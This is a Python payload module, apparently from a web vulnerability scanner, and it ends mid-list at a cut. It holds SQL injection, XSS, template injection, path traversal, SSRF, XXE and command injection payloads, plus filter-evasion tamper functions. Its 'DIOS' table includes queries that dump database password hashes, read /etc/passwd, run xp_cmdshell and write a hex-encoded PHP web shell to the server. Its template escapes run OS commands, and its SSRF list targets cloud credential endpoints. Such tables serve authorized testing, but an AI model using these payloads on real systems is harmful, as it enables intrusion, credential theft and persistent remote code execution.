"""Payload corpus and tamper engine.

Every table here is a reimplementation informed by the source review in
``research/NOTES.md`` (sqlmap XML payloads/tampers, tplmap engine tests,
SSRFmap wrappers, commix separators, XSStrike contexts).  Detection only -
nothing in this module executes a target-side command except a ``sleep`` or an
echo of a random marker, and only when the operator enabled active checks.
"""

from __future__ import annotations

import re
import urllib.parse
from dataclasses import dataclass
from typing import Callable, Iterable

from .. import util


# --------------------------------------------------------------------------- #
# DBMS error signatures (sqlmap data/xml/errors.xml)
# --------------------------------------------------------------------------- #
DB_ERRORS: list[tuple[str, re.Pattern]] = [
    ("MySQL", re.compile(r"SQL syntax.*?MySQL|check the manual that corresponds to your (MySQL|MariaDB)|MySqlException|com\.mysql\.jdbc", re.I)),
    ("MySQL", re.compile(r"Unclosed quotation mark after the character string", re.I)),
    ("MSSQL", re.compile(r"Microsoft OLE DB Provider for SQL Server|SqlException|Incorrect syntax near|Unclosed quotation mark", re.I)),
    ("PostgreSQL", re.compile(r"PostgreSQL.*?ERROR|pg_query\(\)|psql:|valid PostgreSQL result|unterminated quoted string", re.I)),
    ("Oracle", re.compile(r"\bORA-\d{4,5}\b|Oracle error|quoted string not properly terminated", re.I)),
    ("SQLite", re.compile(r"SQLite/JDBCDriver|SQLite\.Exception|sqlite3\.OperationalError|near \".*\": syntax error|sql syntax error:.*?\(at pos \d+\)", re.I)),
    ("Generic", re.compile(r"SQLSTATE\[|JDBC SQLException|ODBC SQL Server Driver|Syntax error in query expression|invalid query", re.I)),
    ("Generic", re.compile(r"System\.Data\.SQLite\.SQLiteException|SqliteException|SQLite error", re.I)),
]

SQL_ERROR_TOKENS = ["'", '"', "\\", "')", "';", "\")", "'--", "'#", "')--", "1'", "1)"]


# --------------------------------------------------------------------------- #
# SQL injection - boolean and time (sqlmap boolean_blind.xml / time_blind.xml)
# --------------------------------------------------------------------------- #
@dataclass(frozen=True)
class BoolPair:
    name: str
    true: str
    false: str


SQL_BOOLEAN: list[BoolPair] = [
    BoolPair("quote-and-1=1", "' AND '1'='1", "' AND '1'='2"),
    BoolPair("quote-and-1=1-comment", "' AND 1=1-- -", "' AND 1=2-- -"),
    BoolPair("quote-and-rand", "' AND {a}={a}-- -", "' AND {a}={b}-- -"),
    BoolPair("double-quote", '" AND "1"="1', '" AND "1"="2'),
    BoolPair("paren", "') AND ('1'='1", "') AND ('1'='2"),
    BoolPair("numeric", " AND 1=1", " AND 1=2"),
    BoolPair("numeric-hash", " AND 1=1#", " AND 1=2#"),
    BoolPair("or-numeric", " OR 1=1-- -", " OR 1=2-- -"),
    BoolPair("mysql-hash", "' AND 1=1#", "' AND 1=2#"),
    BoolPair("mssql-dash", "'; AND 1=1--", "'; AND 1=2--"),
]


@dataclass(frozen=True)
class TimeProbe:
    db: str
    payload: str
    seconds: float


SQL_TIME: list[TimeProbe] = [
    TimeProbe("MySQL", "' AND (SELECT 1 FROM (SELECT(SLEEP({s})))kzr)-- -", 4.0),
    TimeProbe("MySQL", "' AND SLEEP({s})-- -", 4.0),
    TimeProbe("MySQL", "1 AND SLEEP({s})", 4.0),
    TimeProbe("MSSQL", "';WAITFOR DELAY '0:0:{s}'--", 4.0),
    TimeProbe("MSSQL", "';WAITFOR DELAY '0:0:{s}'-- -", 4.0),
    TimeProbe("PostgreSQL", "';SELECT pg_sleep({s})--", 4.0),
    TimeProbe("PostgreSQL", "'||pg_sleep({s})--", 4.0),
    TimeProbe("Oracle", "' AND 1=(SELECT COUNT(*) FROM ALL_USERS WHERE 1=DBMS_PIPE.RECEIVE_MESSAGE('kzr',{s}))--", 4.0),
    TimeProbe("SQLite", "' AND 1=randomblob(600000000)--", 4.0),
]


# DH-HackBar-style DIOS / dump-in-one-shot reference queries.
# The Payload Lab exposes these for manual use; the scanner never dumps data.
SQL_DIOS: dict[str, list[tuple[str, str]]] = {
    "MySQL": [
        ("version", "UNION SELECT NULL,CONCAT(0x7c,version(),0x7c),NULL-- -"),
        ("current user", "UNION SELECT NULL,CONCAT(0x7c,user(),0x7c),NULL-- -"),
        ("database", "UNION SELECT NULL,CONCAT(0x7c,database(),0x7c),NULL-- -"),
        ("hostname", "UNION SELECT NULL,CONCAT(0x7c,@@hostname,0x7c),NULL-- -"),
        ("datadir", "UNION SELECT NULL,CONCAT(0x7c,@@datadir,0x7c),NULL-- -"),
        ("tables", "UNION SELECT NULL,GROUP_CONCAT(table_name SEPARATOR 0x3c62723e),NULL FROM information_schema.tables WHERE table_schema=database()-- -"),
        ("columns", "UNION SELECT NULL,GROUP_CONCAT(column_name SEPARATOR 0x3c62723e),NULL FROM information_schema.columns WHERE table_name=0x7573657273-- -"),
        ("users", "UNION SELECT NULL,GROUP_CONCAT(CONCAT(user,0x3a,password) SEPARATOR 0x3c62723e),NULL FROM mysql.user-- -"),
        ("file read", "UNION SELECT NULL,LOAD_FILE(0x2f6574632f706173737764),NULL-- -"),
        ("write shell", "UNION SELECT NULL,0x3c3f7068702073797374656d28245f4745545b27636d64275d293b3f3e,NULL INTO OUTFILE 0x2f7661722f7777772f68746d6c2f6b7a722e706870-- -"),
    ],
    "MSSQL": [
        ("version", "UNION SELECT NULL,@@version,NULL--"),
        ("current user", "UNION SELECT NULL,SYSTEM_USER,NULL--"),
        ("database", "UNION SELECT NULL,DB_NAME(),NULL--"),
        ("hostname", "UNION SELECT NULL,@@SERVERNAME,NULL--"),
        ("tables", "UNION SELECT NULL,STRING_AGG(name,', '),NULL FROM sys.tables--"),
        ("xpe cmd", "EXEC xp_cmdshell 'whoami'--"),
    ],
    "PostgreSQL": [
        ("version", "UNION SELECT NULL,version(),NULL--"),
        ("current user", "UNION SELECT NULL,current_user,NULL--"),
        ("database", "UNION SELECT NULL,current_database(),NULL--"),
        ("tables", "UNION SELECT NULL,string_agg(tablename,','),NULL FROM pg_tables--"),
        ("read file", "UNION SELECT NULL,pg_read_file('/etc/passwd'),NULL--"),
    ],
    "Oracle": [
        ("version", "UNION SELECT NULL,banner,NULL FROM v$version--"),
        ("current user", "UNION SELECT NULL,user,NULL FROM dual--"),
        ("tables", "UNION SELECT NULL,table_name,NULL FROM all_tables--"),
    ],
    "SQLite": [
        ("version", "UNION SELECT NULL,sqlite_version(),NULL--"),
        ("tables", "UNION SELECT NULL,group_concat(name),NULL FROM sqlite_master WHERE type='table'--"),
    ],
}


# sqlmap tamper reimplementations (subset)
def tamper_space2comment(payload: str) -> str:
    out, quote, dquote = "", False, False
    for ch in payload:
        if ch == "'" and not dquote:
            quote = not quote
        elif ch == '"' and not quote:
            dquote = not dquote
        if ch == " " and not quote and not dquote:
            out += "/**/"
        else:
            out += ch
    return out


def tamper_randomcase(payload: str) -> str:
    import random
    return "".join(c.upper() if random.getrandbits(1) else c.lower() for c in payload)


def tamper_charencode(payload: str) -> str:
    return "".join(f"%{ord(c):02x}" if c.isalnum() or c in "'\"= " else c for c in payload)


def tamper_versioned(payload: str) -> str:
    return re.sub(r"\b(SELECT|UNION|WHERE|AND|OR|FROM)\b", r"/*!\1*/", payload, flags=re.I)


def tamper_apostrophe(payload: str) -> str:
    return payload.replace("'", "%EF%BC%87")


def tamper_equaltolike(payload: str) -> str:
    return re.sub(r"(?<=[A-Za-z0-9_)])\s*=\s*(?=[A-Za-z0-9_'\"])", " LIKE ", payload)


def tamper_between(payload: str) -> str:
    return re.sub(r"(\S+)\s*>\s*(\S+)", r"\1 BETWEEN \2+1 AND \1", payload)


TAMPERS: dict[str, Callable[[str], str]] = {
    "space2comment": tamper_space2comment,
    "randomcase": tamper_randomcase,
    "charencode": tamper_charencode,
    "versioned": tamper_versioned,
    "apostrophe": tamper_apostrophe,
    "equaltolike": tamper_equaltolike,
}


def tamper(payload: str, chain: Iterable[str] = ("space2comment",)) -> str:
    out = payload
    for name in chain:
        fn = TAMPERS.get(name)
        if fn:
            out = fn(out)
    return out


# --------------------------------------------------------------------------- #
# XSS - context aware (XSStrike htmlParser / jsContexter)
# --------------------------------------------------------------------------- #
XSS_MARKER = "kzr{tok}"

XSS_CONTEXTS: dict[str, list[str]] = {
    "html": [
        "<svg/onload=alert('{tok}')>",
        "<img src=x onerror=alert('{tok}')>",
        "'> <svg/onload=alert('{tok}')>",
        '"> <svg/onload=alert(\'{tok}\')>',
        "<details open ontoggle=alert('{tok}')>",
    ],
    "attribute": [
        '" onmouseover="alert(\'{tok}\')" x="',
        "' onmouseover='alert(\"{tok}\")' x='",
        '"><svg/onload=alert(\'{tok}\')>',
        '" autofocus onfocus="alert(\'{tok}\')" x="',
    ],
    "script": [
        "';alert('{tok}')//",
        '";alert("{tok}")//',
        "</script><svg/onload=alert('{tok}')>",
        "\\';alert('{tok}')//",
    ],
    "comment": [
        "--><svg/onload=alert('{tok}')><!--",
        "'--><svg/onload=alert('{tok}')>",
    ],
    "url": [
        "javascript:alert('{tok}')",
        "data:text/html,<svg/onload=alert('{tok}')>",
    ],
}

XSS_POLYGLOTS = [
    "jaVasCript:/*-/*`/*\\`/*'/*\"/**/(/* */oNcliCk=alert('{tok}') )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\\x3csVg/<sVg/oNloAd=alert('{tok}')//>\\x3e",
    "'\"><img src=x onerror=alert('{tok}')>",
    "'\"><svg/onload=alert('{tok}')>",
]

FILTER_PROBE_CHARS = ["'", '"', "<", ">", "(", ")", "{", "}", "[", "]", ";", "/", "&", "#"]

DOM_SINKS = [
    r"document\.write\s*\(", r"\.innerHTML\s*=", r"\.outerHTML\s*=",
    r"eval\s*\(", r"setTimeout\s*\(\s*['\"`]", r"setInterval\s*\(\s*['\"`]",
    r"location\.hash", r"location\.search", r"location\.href\s*=",
    r"insertAdjacentHTML\s*\(", r"document\.createElement\s*\(",
    r"jQuery\.html\s*\(", r"\$\([^)]*\)\.html\s*\(",
]
DOM_SOURCES = [
    r"location\.hash", r"location\.search", r"location\.href", r"document\.URL",
    r"document\.referrer", r"window\.name", r"postMessage", r"localStorage", r"sessionStorage",
]


# --------------------------------------------------------------------------- #
# Template injection (tplmap engine tests)
# --------------------------------------------------------------------------- #
@dataclass(frozen=True)
class SstiProbe:
    engine: str
    template: str
    expected: str


def ssti_probes(a: int, b: int) -> list[SstiProbe]:
    p = str(a * b)
    return [
        SstiProbe("Jinja2/Twig/Nunjucks", "{{%d*%d}}" % (a, b), p),
        SstiProbe("Jinja2 expr", "{{%d*%d}}{{'7'*3}}" % (a, b), p + "777"),
        SstiProbe("Mako/Freemarker/EL", "${%d*%d}" % (a, b), p),
        SstiProbe("Smarty", "{%d*%d}" % (a, b), p),
        SstiProbe("ERB/EJS", "<%%= %d*%d %%>" % (a, b), p),
        SstiProbe("Velocity", "#set($kz=%d*%d)$kz" % (a, b), p),
        SstiProbe("Tornado", "{{%d*%d}}" % (a, b), p),
        SstiProbe("Django", "{{%d|add:%d}}" % (a, b), str(a + b)),
        SstiProbe("Spring EL", "*{%d*%d}" % (a, b), p),
    ]


SSTI_ESCAPE = {
    "Jinja2": "{{ cycler.__init__.__globals__.os.popen('id').read() }}",
    "Twig": "{{_self.env.registerUndefinedFilterCallback('exec')}}{{_self.env.getFilter('id')}}",
    "Freemarker": '<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}',
    "Mako": "${__import__('os').popen('id').read()}",
    "Smarty": '{php}echo shell_exec("id");{/php}',
}


# --------------------------------------------------------------------------- #
# LFI / RFI (nikto file retrieval + php wrappers)
# --------------------------------------------------------------------------- #
@dataclass(frozen=True)
class LfiProbe:
    name: str
    payload: str
    signature: str


LFI_PROBES: list[LfiProbe] = [
    LfiProbe("unix passwd (deep)", "../../../../../../etc/passwd", "root:x:0:0"),
    LfiProbe("unix passwd (short)", "../../etc/passwd", "root:x:0:0"),
    LfiProbe("unix passwd (null)", "../../../../etc/passwd%00", "root:x:0:0"),
    LfiProbe("unix passwd (double-dot)", "....//....//....//etc/passwd", "root:x:0:0"),
    LfiProbe("unix passwd (encoded)", "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd", "root:x:0:0"),
    LfiProbe("unix passwd (backslash)", "..\\..\\..\\..\\etc\\passwd", "root:x:0:0"),
    LfiProbe("windows win.ini", "..\\..\\..\\..\\windows\\win.ini", "[extensions]"),
    LfiProbe("windows win.ini (slash)", "../../../../windows/win.ini", "[extensions]"),
    LfiProbe("windows boot.ini", "..\\..\\..\\boot.ini", "[boot loader]"),
    LfiProbe("proc environ", "../../../../proc/self/environ", "PATH="),
    LfiProbe("php filter base64", "php://filter/convert.base64-encode/resource=index.php", "PD9waHA"),
    LfiProbe("php filter source", "php://filter/read=convert.base64-encode/resource=../index.php", "PD9waHA"),
    LfiProbe("data wrapper", "data://text/plain;base64,S3paUi1SRkktT0s=", "KzZRSS1SRkktT0s"),
    LfiProbe("expect wrapper", "expect://id", "uid="),
]

RFI_MARKER = "KZR_RFI_OK"


# --------------------------------------------------------------------------- #
# Command injection (commix separators + sleep/ping proof)
# --------------------------------------------------------------------------- #
@dataclass(frozen=True)
class CmdiProbe:
    os: str
    payload: str
    seconds: float


def cmdi_probes(seconds: int = 4) -> list[CmdiProbe]:
    return [
        CmdiProbe("unix", "; sleep {s} ;", seconds),
        CmdiProbe("unix", "| sleep {s}", seconds),
        CmdiProbe("unix", "|| sleep {s}", seconds),
        CmdiProbe("unix", "& sleep {s}", seconds),
        CmdiProbe("unix", "$(sleep {s})", seconds),
        CmdiProbe("unix", "`sleep {s}`", seconds),
        CmdiProbe("unix", "%0a sleep {s}", seconds),
        CmdiProbe("unix", "%0d%0a sleep {s}", seconds),
        CmdiProbe("windows", "| ping -n {n} 127.0.0.1", seconds),
        CmdiProbe("windows", "& ping -n {n} 127.0.0.1", seconds),
        CmdiProbe("windows", "& timeout /T {s} /NOBREAK", seconds),
    ]


CMDI_ECHO = [";echo {marker}", "|echo {marker}", "&echo {marker}", "&&echo {marker}", "$(echo {marker})"]


# --------------------------------------------------------------------------- #
# SSRF (SSRFmap wrappers and cloud metadata table)
# --------------------------------------------------------------------------- #
@dataclass(frozen=True)
class SsrfTarget:
    name: str
    url: str
    signature: str = ""


SSRF_TARGETS: list[SsrfTarget] = [
    SsrfTarget("aws-imds-v1", "http://169.254.169.254/latest/meta-data/", "ami-id"),
    SsrfTarget("aws-imds-v2", "http://169.254.169.254/latest/meta-data/iam/security-credentials/", "AccessKeyId"),
    SsrfTarget("gcp-metadata", "http://metadata.google.internal/computeMetadata/v1/instance/", "attributes"),
    SsrfTarget("azure-imds", "http://169.254.169.254/metadata/instance?api-version=2021-02-01", "compute"),
    SsrfTarget("alibaba", "http://100.100.100.200/latest/meta-data/", "instance-id"),
    SsrfTarget("oracle", "http://192.0.0.192/latest/meta-data/", "compartmentId"),
    SsrfTarget("k8s", "https://kubernetes.default.svc/api", "\"kind\""),
    SsrfTarget("docker-api", "http://127.0.0.1:2375/version", "ApiVersion"),
    SsrfTarget("redis", "dict://127.0.0.1:6379/info", "redis_version"),
    SsrfTarget("elastic", "http://127.0.0.1:9200/", "cluster_name"),
    SsrfTarget("local-file", "file:///etc/passwd", "root:x:0:0"),
    SsrfTarget("local-file-win", "file:///c:/windows/win.ini", "[extensions]"),
]

SSRF_WRAPPERS = ["http://{ip}:{port}/{path}", "https://{ip}:{port}/{path}", "file://{path}", "gopher://{ip}:{port}/_{path}", "dict://{ip}:{port}/{path}"]


# --------------------------------------------------------------------------- #
# XXE
# --------------------------------------------------------------------------- #
XXE_FILE = """<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE kzr [ <!ENTITY xxe SYSTEM "{uri}"> ]>
<kzr><name>&xxe;</name></kzr>"""

XXE_OOB = """<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE kzr [ <!ENTITY % remote SYSTEM "{callback}"> %remote; ]>
<kzr>kzr</kzr>"""

XXE_PARAM_OOB = """<?xml version="1.0"?>
<!DOCTYPE kzr [<!ENTITY % xxe SYSTEM "{callback}"> %xxe;]>
<kzr>kzr</kzr>"""


# --------------------------------------------------------------------------- #
# Redirect / CRLF / NoSQL / LDAP / XPath
# --------------------------------------------------------------------------- #
OPEN_REDIRECT_PAYLOADS = [
    "https://example.com/",
    "//example.com/",
    "///example.com/",
    "/\\example.com/",
    "https://example.com%2f..",
    "https:example.com",
    "//example.com/%2f..",
]

REDIRECT_MARKER_HOST = "example.com"

CRLF_PAYLOADS = [
    "%0d%0aKzr-Injected: {tok}",
    "%0aKzr-Injected: {tok}",
    "%E5%98%8A%E5%98%8DKzr-Injected: {tok}",
    "%0d%0a%0d%0a<script>alert('{tok}')</script>",
]

NOSQL_PAYLOADS = [
    "[$ne]=kzr", "[$gt]=", "[$regex]=.*", "[$where]=1", '{"$ne":null}',
]

LDAP_PAYLOADS = [
    "*)(uid=*))(|(uid=*", "*", "admin*", "*)(objectClass=*", ")(cn=*",
]
LDAP_ERRORS = re.compile(r"LDAPException|javax\.naming|Protocol error|invalid DN|ldap_search|LDAP bind", re.I)

XPATH_PAYLOADS = [
    "' or '1'='1", "x' or name()='username' or 'x'='y", "'] | //* | //*['",
]
XPATH_ERRORS = re.compile(r"XPathException|XPath syntax|Invalid expression|org\.apache\.xpath|System\.Xml\.XPath", re.I)


# --------------------------------------------------------------------------- #
# secrets / JWT (Retire.js + jwt_tool review)
# --------------------------------------------------------------------------- #
SECRET_PATTERNS: list[tuple[str, re.Pattern]] = [
    ("AWS access key", re.compile(r"\bAKIA[0-9A-Z]{16}\b")),
    ("AWS secret key", re.compile(r"(?i)aws.{0,20}secret.{0,20}['\"][0-9a-zA-Z/+]{40}['\"]")),
    ("Google API key", re.compile(r"\bAIza[0-9A-Za-z\-_]{35}\b")),
    ("Stripe secret", re.compile(r"\bsk_live_[0-9a-zA-Z]{16,}\b")),
    ("GitHub token", re.compile(r"\bgh[pousr]_[0-9A-Za-z]{30,}\b")),
    ("Slack token", re.compile(r"\bxox[baprs]-[0-9A-Za-z-]{10,}\b")),
    ("JWT", re.compile(r"\beyJ[A-Za-z0-9_-]{8,}\.[A-Za-z0-9_-]{8,}\.[A-Za-z0-9_-]{8,}\b")),
    ("private key", re.compile(r"-----BEGIN (RSA |EC |OPENSSH )?PRIVATE KEY-----")),
    ("basic auth URL", re.compile(r"[a-z][a-z0-9+.-]*://[^/\s:@]+:[^/\s@]+@[^/\s]+", re.I)),
    ("sqlalchemy uri", re.compile(r"(?i)(postgres|mysql|mongodb)://[^\s'\"]+:[^\s'\"]+@")),
]

JWT_WEAK_KEYS = [
    "secret", "password", "123456", "changeme", "jwt", "key", "admin", "secretkey",
    "your-256-bit-secret", "supersecret", "jwtsecret", "test", "dev", "private",
]


# --------------------------------------------------------------------------- #
# sensitive paths (nikto db_tests + common exposure lists)
# --------------------------------------------------------------------------- #
SENSITIVE_PATHS: list[tuple[str, str, str]] = [
    # path, signature (empty = status based), severity when found
    (".git/HEAD", "ref:", "high"),
    (".git/config", "[core]", "high"),
    (".git/index", "DIRC", "medium"),
    (".svn/entries", "dir", "medium"),
    (".hg/requires", "revlog", "medium"),
    (".env", "=", "high"),
    (".env.local", "=", "high"),
    (".env.bak", "=", "high"),
    (".env.production", "=", "high"),
    ("config.php.bak", "<?php", "high"),
    ("config.php~", "<?php", "high"),
    ("config.php.save", "<?php", "high"),
    ("wp-config.php.bak", "DB_PASSWORD", "high"),
    ("wp-config.php~", "DB_PASSWORD", "high"),
    ("web.config", "<configuration", "medium"),
    (".htaccess", "RewriteEngine", "low"),
    (".htpasswd", ":$apr1$", "high"),
    ("phpinfo.php", "PHP Version", "medium"),
    ("info.php", "PHP Version", "medium"),
    ("test.php", "PHP Version", "low"),
    ("server-status", "Apache Server Status", "medium"),
    ("server-info", "Apache Server Information", "medium"),
    ("actuator", "\"_links\"", "high"),
    ("actuator/env", "propertySources", "high"),
    ("actuator/heapdump", "JAVA PROFILE", "high"),
    ("actuator/mappings", "mappings", "medium"),
    ("actuator/health", "\"status\"", "low"),
    ("env", "\"path\"", "medium"),
    ("swagger-ui.html", "swagger", "medium"),
    ("swagger-ui/", "swagger", "medium"),
    ("swagger.json", "\"swagger\"", "medium"),
    ("openapi.json", "\"openapi\"", "medium"),
    ("api-docs", "\"swagger\"", "medium"),
    ("v2/api-docs", "\"swagger\"", "medium"),
    ("v3/api-docs", "\"openapi\"", "medium"),
    ("graphiql", "GraphiQL", "medium"),
    ("graphql", "__schema", "medium"),
    ("backup.zip", "PK\x03\x04", "high"),
    ("backup.tar.gz", "\x1f\x8b", "high"),
    ("site.zip", "PK\x03\x04", "high"),
    ("www.zip", "PK\x03\x04", "high"),
    ("html.zip", "PK\x03\x04", "high"),
    ("backup.sql", "CREATE TABLE", "high"),
    ("dump.sql", "CREATE TABLE", "high"),
    ("database.sql", "CREATE TABLE", "high"),
    ("db.sql", "INSERT INTO", "high"),
    ("id_rsa", "BEGIN RSA PRIVATE KEY", "critical"),
    ("id_dsa", "BEGIN DSA PRIVATE KEY", "critical"),
    (".ssh/id_rsa", "BEGIN RSA PRIVATE KEY", "critical"),
    (".aws/credentials", "aws_access_key_id", "critical"),
    (".npmrc", "_authToken", "high"),
    (".docker/config.json", "auths", "high"),
    ("docker-compose.yml", "services:", "medium"),
    ("Dockerfile", "FROM ", "low"),
    ("composer.json", "\"require\"", "low"),
    ("composer.lock", "\"packages\"", "low"),
    ("package.json", "\"dependencies\"", "low"),
    ("package-lock.json", "\"lockfileVersion\"", "low"),
    ("yarn.lock", "# yarn lockfile", "low"),
    ("Gemfile.lock", "GEM", "low"),
    ("requirements.txt", "==", "low"),
    ("Pipfile.lock", "default", "low"),
    (".DS_Store", "Bud1", "low"),
    (".idea/workspace.xml", "<project", "low"),
    (".vscode/settings.json", "{", "low"),
    ("Thumbs.db", "", "low"),
    ("crossdomain.xml", "<cross-domain-policy", "medium"),
    ("clientaccesspolicy.xml", "<access-policy", "medium"),
    ("security.txt", "Contact:", "info"),
    (".well-known/security.txt", "Contact:", "info"),
    ("robots.txt", "Disallow", "info"),
    ("sitemap.xml", "<urlset", "info"),
    ("CHANGELOG.md", "#", "info"),
    ("README.md", "#", "info"),
    ("error.log", "PHP", "medium"),
    ("debug.log", "PHP", "medium"),
    ("access.log", "GET /", "medium"),
    ("storage/logs/laravel.log", "production.ERROR", "high"),
    ("var/log/laravel.log", "production.ERROR", "high"),
    ("_debug_toolbar", "debug", "medium"),
    ("__debug__/", "debug", "medium"),
    ("console", "Console", "medium"),
    ("jmx-console/", "JBoss", "high"),
    ("invoker/JMXInvokerServlet", "JBoss", "critical"),
    ("manager/html", "Tomcat Manager", "high"),
    ("host-manager/html", "Tomcat", "medium"),
    ("solr/", "Solr", "medium"),
    ("kibana", "kibana", "medium"),
    ("grafana/", "Grafana", "medium"),
    ("zabbix/", "Zabbix", "medium"),
    ("phpmyadmin/", "phpMyAdmin", "medium"),
    ("pma/", "phpMyAdmin", "medium"),
    ("adminer.php", "adminer", "medium"),
    ("server.php", "PEAR", "low"),
    ("wp-json/wp/v2/users", "slug", "medium"),
    ("xmlrpc.php", "XML-RPC", "medium"),
    ("readme.html", "WordPress", "low"),
    ("license.txt", "WordPress", "low"),
    ("backup/", "Index of", "high"),
    ("backups/", "Index of", "high"),
    ("old/", "Index of", "medium"),
    ("tmp/", "Index of", "medium"),
    ("uploads/", "Index of", "medium"),
    ("files/", "Index of", "low"),
]

ADMIN_PATHS = [
    "admin/", "admin/login", "admin/login.php", "admin/index.php", "administrator/",
    "administrator/index.php", "admin.php", "adminpanel/", "admin_area/", "adminarea/",
    "wp-admin/", "wp-login.php", "login", "login.php", "login.html", "signin",
    "user/login", "users/login", "auth/login", "account/login", "cpanel", "cpanel/",
    "phpmyadmin/", "pma/", "adminer.php", "manager/html", "host-manager/html",
    "jenkins/", "jenkins/login", "grafana/login", "kibana/", "zabbix/", "zabbix.php",
    "console/", "console/login", "webconsole/", "admin-console/", "system/",
    "admin/index", "admin/home", "admin/dashboard", "staff/", "moderator/",
]

# default credential pairs, deliberately tiny and rate limited (hydra review)
DEFAULT_CREDS = [
    ("admin", "admin"), ("admin", "password"), ("admin", "admin123"),
    ("administrator", "administrator"), ("root", "root"), ("root", "toor"),
    ("test", "test"), ("guest", "guest"), ("user", "user"),
]

DEFAULT_SERVICE_CREDS = {
    "ftp": [("anonymous", "anonymous"), ("admin", "admin"), ("ftp", "ftp")],
    "ssh": [("root", "root"), ("admin", "admin"), ("pi", "raspberry")],
    "mysql": [("root", ""), ("root", "root"), ("root", "toor")],
    "postgres": [("postgres", "postgres"), ("postgres", "")],
    "redis": [("", ""), ("", "redis")],
    "mongodb": [("", "")],
    "elasticsearch": [("", "")],
    "docker": [("", "")],
}


# --------------------------------------------------------------------------- #
# tech / WAF signatures (whatweb + Wappalyzer + wafw00f)
# --------------------------------------------------------------------------- #
TECH_SIGNATURES: list[dict] = [
    {"name": "WordPress", "category": "CMS", "body": r"/wp-content/|/wp-includes/|wp-json", "meta": r"generator\" content=\"WordPress"},
    {"name": "Drupal", "category": "CMS", "body": r"Drupal\.settings|/sites/default/files/|X-Generator: Drupal", "header": {"X-Generator": "Drupal"}},
    {"name": "Joomla", "category": "CMS", "body": r"/media/system/js/|content=\"Joomla", "meta": r"generator\" content=\"Joomla"},
    {"name": "Magento", "category": "E-commerce", "body": r"mage/cookies|Magento"},
    {"name": "Shopify", "category": "E-commerce", "body": r"cdn\.shopify\.com|Shopify\.theme"},
    {"name": "PrestaShop", "category": "E-commerce", "body": r"prestashop|PrestaShop"},
    {"name": "Laravel", "category": "Framework", "cookies": ["laravel_session"], "body": r"laravel|Laravel"},
    {"name": "Django", "category": "Framework", "headers": {"X-Frame-Options": "DENY"}, "cookies": ["csrftoken"], "body": r"csrfmiddlewaretoken"},
    {"name": "Ruby on Rails", "category": "Framework", "cookies": ["_rails", "_session_id"], "headers": {"X-Powered-By": "Phusion Passenger"}},
    {"name": "Spring", "category": "Framework", "cookies": ["JSESSIONID"], "body": r"Whitelabel Error Page|/actuator"},
    {"name": "ASP.NET", "category": "Framework", "headers": {"X-Powered-By": "ASP.NET"}, "cookies": ["ASP.NET_SessionId"], "body": r"__VIEWSTATE"},
    {"name": "Express", "category": "Framework", "headers": {"X-Powered-By": "Express"}},
    {"name": "PHP", "category": "Language", "headers": {"X-Powered-By": "PHP"}, "cookies": ["PHPSESSID"]},
    {"name": "Java", "category": "Language", "cookies": ["JSESSIONID"], "body": r"\.jsp|java\.lang\."},
    {"name": "Python", "category": "Language", "headers": {"Server": "Werkzeug|gunicorn|uvicorn|Python"}},
    {"name": "Node.js", "category": "Language", "headers": {"X-Powered-By": "Express"}},
    {"name": "nginx", "category": "Server", "headers": {"Server": "nginx"}},
    {"name": "Apache", "category": "Server", "headers": {"Server": "Apache"}},
    {"name": "IIS", "category": "Server", "headers": {"Server": "Microsoft-IIS"}},
    {"name": "Tomcat", "category": "Server", "headers": {"Server": "Apache-Coyote|Tomcat"}},
    {"name": "Cloudflare", "category": "CDN", "headers": {"Server": "cloudflare", "cf-ray": "."}},
    {"name": "Amazon CloudFront", "category": "CDN", "headers": {"X-Amz-Cf-Id": ".", "Via": "CloudFront"}},
    {"name": "Akamai", "category": "CDN", "headers": {"Server": "AkamaiGHost"}},
    {"name": "Fastly", "category": "CDN", "headers": {"X-Served-By": "cache-", "Via": "varnish"}},
    {"name": "Google Analytics", "category": "Analytics", "body": r"google-analytics\.com|googletagmanager\.com"},
    {"name": "React", "category": "JavaScript", "body": r"react(?:-dom)?(?:\.production)?\.min\.js|__REACT"},
    {"name": "Vue.js", "category": "JavaScript", "body": r"vue(?:\.min)?\.js|__VUE__"},
    {"name": "Angular", "category": "JavaScript", "body": r"angular(?:\.min)?\.js|ng-version="},
    {"name": "jQuery", "category": "JavaScript", "body": r"jquery(?:-[\d.]+)?(?:\.min)?\.js", "version": r"jquery[-.]([\d.]+)"},
    {"name": "Bootstrap", "category": "CSS", "body": r"bootstrap(?:\.min)?\.css", "version": r"bootstrap[/-]([\d.]+)"},
    {"name": "Swagger UI", "category": "API", "body": r"swagger-ui|Swagger UI"},
    {"name": "GraphQL", "category": "API", "body": r"graphql|GraphiQL"},
    {"name": "Jenkins", "category": "DevOps", "headers": {"X-Jenkins": "."}, "body": r"Jenkins"},
    {"name": "GitLab", "category": "DevOps", "body": r"GitLab|gitlab"},
    {"name": "Grafana", "category": "DevOps", "body": r"Grafana"},
]

WAF_SIGNATURES: list[dict] = [
    {"name": "Cloudflare", "headers": [("server", r"cloudflare"), ("cf-ray", r".+")], "cookies": [r"__cfduid", r"cf_clearance"]},
    {"name": "AWS WAF / ELB", "headers": [("x-amz-id", r".+"), ("x-amz-request-id", r".+"), ("x-amzn-requestid", r".+")], "cookies": [r"^aws.?alb="]},
    {"name": "Sucuri", "headers": [("x-sucuri-id", r".+"), ("x-sucuri-cache", r".+"), ("server", r"sucuri")], "body": [r"Access Denied.{0,6}?Sucuri Website Firewall", r"sucuri\.net/privacy"]},
    {"name": "Wordfence", "headers": [("server", r"wf[_\-]?waf")], "body": [r"Generated by Wordfence", r"broke one of (the )?Wordfence"]},
    {"name": "ModSecurity", "headers": [("server", r"mod_security|Mod_Security|NOYB")], "body": [r"This error was generated by Mod.?Security", r"mod.security.rules triggered", r"/modsecurity[\-_]errorpage/"]},
    {"name": "Imperva Incapsula", "headers": [("x-cdn", r"incapsula"), ("x-iinfo", r".+")], "cookies": [r"incap_ses", r"visid_incap"], "body": [r"Incapsula incident"]},
    {"name": "F5 BIG-IP", "headers": [("server", r"big-?ip|BIG-IP")], "cookies": [r"^TS[0-9a-f]{8}=", r"BIGipServer"]},
    {"name": "Akamai", "headers": [("server", r"AkamaiGHost"), ("x-akamai-transformed", r".+")]},
    {"name": "Fastly", "headers": [("x-served-by", r"cache-"), ("x-fastly-request-id", r".+")]},
